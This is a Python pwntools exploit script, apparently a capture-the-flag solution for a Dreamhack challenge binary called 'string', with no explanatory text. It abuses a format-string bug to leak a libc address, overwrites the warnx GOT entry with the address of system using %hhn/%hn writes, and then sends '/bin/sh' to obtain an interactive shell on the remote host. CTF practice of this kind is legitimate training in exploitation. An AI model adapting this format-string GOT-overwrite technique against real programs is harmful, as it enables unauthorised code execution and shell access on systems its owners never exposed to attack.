#!/usr/bin/python3

from pwn import *

exe = ELF("./string_patched")
libc = ELF("./libc.so.6")

context.binary = exe

s   = lambda data: p.send(data)
sa  = lambda msg, data: p.sendafter(msg, data)
sl  = lambda data: p.sendline(data)
sla = lambda msg, data: p.sendlineafter(msg, data)
sn  = lambda num: p.send(str(num).encode())
sna = lambda msg, num: p.sendafter(msg, str(num).encode())
sln = lambda num: p.sendline(str(num).encode())
slna = lambda msg, num: p.sendlineafter(msg, str(num).encode())
def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''
        b*input+26
        b*print+6
        c
        ''')
        input()


if args.REMOTE:
    p = remote('host3.dreamhack.games', 22523)
else:
    p = process([exe.path])
GDB()
sla(b'> ', b'1')
sa(b'Input: ', b'%71$p')
sla(b'> ', b'2')
p.recvuntil(b'string: ')
libc_leak = int(p.recvline(), 16)
log.info(f"libc_leak : {hex(libc_leak)}")
libc.address = libc_leak - 0x18637
log.info(f"libc_base : {hex(libc.address)}")

system = libc.address + 0x3a940

sla(b'> ', b'1')
payload = f'%{system & 0xff}c%13$hhn'.encode()
payload += f'%{((system >> 8) & 0xffff) - (system & 0xff)}c%14$hn'.encode()
payload = payload.ljust(32, b'P')
payload += p32(exe.got.warnx)
payload += p32(exe.got.warnx + 1)
sa(b'Input: ', payload)
sla(b'> ', b'2')

sla(b'> ', b'1')
sa(b'Input: ', b'/bin/sh\0')
sla(b'> ', b'2')






p.interactive()

